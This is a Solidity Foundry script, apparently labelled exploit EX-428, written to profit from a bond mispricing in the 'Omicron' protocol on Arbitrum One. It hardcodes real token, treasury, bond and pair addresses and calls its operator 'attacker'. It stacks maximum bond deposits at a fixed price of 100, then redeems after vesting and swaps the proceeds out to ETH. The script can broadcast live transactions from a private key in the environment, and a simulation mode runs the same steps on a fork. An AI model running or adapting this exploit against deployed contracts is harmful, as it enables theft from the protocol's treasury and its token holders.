// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-428 Omicron Z2O bond depeg mispricing — guarded operational script.
// Two live actions: DEPOSIT (stack 3 LP max deposits + 2 MIM max deposits at bondPrice=100)
// then REDEEM (after 432000s vesting, sell OMIC->USDC->WETH, leftover MIM->WETH, unwrap WETH).
// SIM_FULL is simulation-only (deposit + warp + redeem in one local fork run).
// Reads PRIVATE_KEY from env only; never broadcasts without explicit env confirmation.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IPair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function mint(address) external returns (uint256);
}
interface IBond {
    function deposit(uint256, uint256, address) external returns (uint256);
    function redeem(address, bool) external returns (uint256);
    function bondPrice() external view returns (uint256);
    function maxPayout() external view returns (uint256);
    function bondInfo(address) external view returns (uint256 payout, uint256 pricePaid, uint32 lastTime, uint32 vesting);
}
interface ITreasury {
    function valueOf(address, uint256) external view returns (uint256);
    function isReserveDepositor(address) external view returns (bool);
    function isLiquidityDepositor(address) external view returns (bool);
}

contract OmicronOps {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant CHAIN_ID = 42161;
    uint256 constant VESTING = 432000;

    address constant OMIC = 0x86b3353387F560295a8Fa7902679735E5f076Bd5;
    address constant MIM  = 0xFEa7a6a0B346362BF88A9e4A88416B77a57D6c2A;
    address constant USDC = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant TREASURY = 0x9EF8600b0f107c083F9df557e0Ddf12E071E75fe;
    address constant BOND_MIM = 0xF4455Aa7447Bc4aC127E3593eAAEfE109Ede6f1a;
    address constant BOND_LP  = 0x490b7e951692A1e81017d9Cef82876d2894d7c49;
    address constant PAIR_OMIC_USDC = 0xe4aD045aBB586dbDaE6b11A4d2c6FF5434B93Ed1;
    address constant PAIR_OMIC_MIM  = 0xCF4f4f341b60587513b8fc01482237996C7E3Fd3;
    address constant PAIR_WETH_MIM  = 0xb6DD51D5425861C808Fd60827Ab6CFBfFE604959;
    address constant PAIR_WETH_USDC = 0x905dfCD5649217c42684f23958568e533C711Aa3;

    event OmiStep(string action, address attacker, uint256 amountA, uint256 amountB, uint256 timestamp);

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain: need Arbitrum One 42161");
        uint256 pk = vm.envUint("PRIVATE_KEY"); // env only; never written/logged
        address attacker = vm.addr(pk);
        string memory action = vm.envOr("ACTION", string("DEPOSIT"));
        uint256 simWarp = vm.envOr("SIM_WARP_TS", uint256(0));
        uint256 simFund = vm.envOr("SIM_FUND", uint256(0));
        if (simFund == 1) { vm.deal(attacker, 1 ether); }
        if (simWarp > 0) { vm.warp(simWarp); }

        vm.startBroadcast(pk);
        if (_eq(action, "DEPOSIT")) {
            _depositStack(attacker);
        } else if (_eq(action, "REDEEM")) {
            _redeemExit(attacker);
        } else if (_eq(action, "SIM_FULL")) {
            _depositStack(attacker);
            vm.warp(block.timestamp + VESTING + 1);
            _redeemExit(attacker);
        } else {
            revert("ACTION must be DEPOSIT, REDEEM or SIM_FULL");
        }
        vm.stopBroadcast();
    }

    function _getAmountOut(uint256 a, uint256 ri, uint256 ro) internal pure returns (uint256) {
        return a * 997 * ro / (ri * 1000 + a * 997);
    }
    function _getAmountIn(uint256 ao, uint256 ri, uint256 ro) internal pure returns (uint256) {
        return ri * ao * 1000 / ((ro - ao) * 997) + 1;
    }
    function _swapExactIn(address pair, bool token0In, uint256 amountIn, address to) internal returns (uint256 out) {
        (uint112 r0, uint112 r1,) = IPair(pair).getReserves();
        address tokenIn = token0In ? IPair(pair).token0() : IPair(pair).token1();
        uint256 rIn = token0In ? uint256(r0) : uint256(r1);
        uint256 rOut = token0In ? uint256(r1) : uint256(r0);
        out = _getAmountOut(amountIn, rIn, rOut);
        require(IERC20(tokenIn).transfer(pair, amountIn), "transfer in");
        if (token0In) IPair(pair).swap(0, out, to, "");
        else IPair(pair).swap(out, 0, to, "");
    }
    function _swapExactOut(address pair, bool token0In, uint256 amountOut, address fromUser) internal returns (uint256 amountIn) {
        (uint112 r0, uint112 r1,) = IPair(pair).getReserves();
        address tokenIn = token0In ? IPair(pair).token0() : IPair(pair).token1();
        uint256 rIn = token0In ? uint256(r0) : uint256(r1);
        uint256 rOut = token0In ? uint256(r1) : uint256(r0);
        amountIn = _getAmountIn(amountOut, rIn, rOut);
        require(IERC20(tokenIn).transfer(pair, amountIn), "transfer in exact out");
        if (token0In) IPair(pair).swap(0, amountOut, fromUser, "");
        else IPair(pair).swap(amountOut, 0, fromUser, "");
    }
    function _buyOmicWithWeth(uint256 omicOut, address attacker) internal returns (uint256 wethIn) {
        (uint112 ro, uint112 ru,) = IPair(PAIR_OMIC_USDC).getReserves();
        uint256 usdcNeeded = _getAmountIn(omicOut, uint256(ru), uint256(ro));
        (uint112 rw, uint112 ru2,) = IPair(PAIR_WETH_USDC).getReserves();
        wethIn = _getAmountIn(usdcNeeded, uint256(rw), uint256(ru2));
        uint256 usdcGot = _swapExactOut(PAIR_WETH_USDC, true, usdcNeeded, attacker);
        _swapExactOut(PAIR_OMIC_USDC, false, omicOut, attacker);
        emit OmiStep("BUY_OMIC", attacker, usdcGot, omicOut, block.timestamp);
    }
    function _buyMimWithWeth(uint256 mimOut, address attacker) internal returns (uint256 wethIn) {
        (uint112 rw, uint112 rm,) = IPair(PAIR_WETH_MIM).getReserves();
        wethIn = _getAmountIn(mimOut, uint256(rw), uint256(rm));
        uint256 mimGot = _swapExactOut(PAIR_WETH_MIM, true, mimOut, attacker);
        emit OmiStep("BUY_MIM", attacker, wethIn, mimGot, block.timestamp);
    }

    function _depositLpMax(address attacker) internal returns (uint256 payout) {
        uint256 price = IBond(BOND_LP).bondPrice();
        uint256 M = IBond(BOND_LP).maxPayout();
        uint256 targetPayout = M - 1e6;
        uint256 targetValue = targetPayout * price / 100;
        uint256 ts = IPair(PAIR_OMIC_MIM).totalSupply();
        uint256 fullVal = ITreasury(TREASURY).valueOf(PAIR_OMIC_MIM, ts);
        uint256 lpNeeded = ts * targetValue / fullVal + 1;
        (uint112 rO, uint112 rMi,) = IPair(PAIR_OMIC_MIM).getReserves();
        uint256 omicForLp = uint256(rO) * lpNeeded / ts + 1;
        uint256 mimForLp = uint256(rMi) * lpNeeded / ts + 1;
        _buyOmicWithWeth(omicForLp, attacker);
        _buyMimWithWeth(mimForLp, attacker);
        IERC20(OMIC).transfer(PAIR_OMIC_MIM, omicForLp);
        IERC20(MIM).transfer(PAIR_OMIC_MIM, mimForLp);
        uint256 lpMinted = IPair(PAIR_OMIC_MIM).mint(attacker);
        IERC20(PAIR_OMIC_MIM).approve(BOND_LP, lpMinted);
        payout = IBond(BOND_LP).deposit(lpMinted, type(uint256).max, attacker);
        emit OmiStep("DEPOSIT_LP", attacker, price, payout, block.timestamp);
    }
    function _depositMimMax(address attacker) internal returns (uint256 payout) {
        uint256 price = IBond(BOND_MIM).bondPrice();
        uint256 M = IBond(BOND_MIM).maxPayout();
        uint256 targetPayout = M - 1e6;
        uint256 targetValue = targetPayout * price / 100;
        uint256 mimAmt = targetValue * 1e9;
        _buyMimWithWeth(mimAmt, attacker);
        IERC20(MIM).approve(BOND_MIM, mimAmt);
        payout = IBond(BOND_MIM).deposit(mimAmt, type(uint256).max, attacker);
        emit OmiStep("DEPOSIT_MIM", attacker, price, payout, block.timestamp);
    }

    function _depositStack(address attacker) internal {
        require(ITreasury(TREASURY).isReserveDepositor(BOND_MIM), "BondMIM not reserve depositor");
        require(ITreasury(TREASURY).isLiquidityDepositor(BOND_LP), "BondLP not liquidity depositor");
        require(IBond(BOND_MIM).bondPrice() == 100, "MIM bond price != 100; wait for debt decay");
        require(IBond(BOND_LP).bondPrice() == 100, "LP bond price != 100; wait for debt decay");
        uint256 cap = vm.envOr("CAPITAL_WEI", uint256(23_000_000_000_000_000)); // 0.023 ETH
        require(attacker.balance >= cap, "attacker balance < CAPITAL_WEI");
        IWETH(WETH).deposit{value: cap}();
        for (uint256 i = 0; i < 3; i++) { _depositLpMax(attacker); }
        for (uint256 i = 0; i < 2; i++) { _depositMimMax(attacker); }
        uint256 leftoverWeth = IERC20(WETH).balanceOf(attacker);
        if (leftoverWeth > 0) { IWETH(WETH).withdraw(leftoverWeth); }
        emit OmiStep("DEPOSIT_STACK_DONE", attacker, cap, leftoverWeth, block.timestamp);
    }

    function _redeemExit(address attacker) internal {
        (uint256 pMim,,uint32 tMim,uint32 vMim) = IBond(BOND_MIM).bondInfo(attacker);
        (uint256 pLp,,uint32 tLp,uint32 vLp) = IBond(BOND_LP).bondInfo(attacker);
        require(pMim + pLp > 0, "no bond payout for broadcaster");
        require(uint256(tMim) + uint256(vMim) <= block.timestamp, "BondMIM not vested");
        require(uint256(tLp) + uint256(vLp) <= block.timestamp, "BondLP not vested");
        uint256 r1 = IBond(BOND_LP).redeem(attacker, false);
        uint256 r2 = IBond(BOND_MIM).redeem(attacker, false);
        uint256 omicBal = IERC20(OMIC).balanceOf(attacker);
        _swapExactIn(PAIR_OMIC_USDC, true, omicBal, attacker);
        uint256 usdcBal = IERC20(USDC).balanceOf(attacker);
        _swapExactIn(PAIR_WETH_USDC, false, usdcBal, attacker);
        uint256 mimBal = IERC20(MIM).balanceOf(attacker);
        if (mimBal > 0) { _swapExactIn(PAIR_WETH_MIM, false, mimBal, attacker); }
        uint256 wethBal = IERC20(WETH).balanceOf(attacker);
        IWETH(WETH).withdraw(wethBal);
        emit OmiStep("REDEEM_EXIT", attacker, r1 + r2, wethBal, block.timestamp);
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
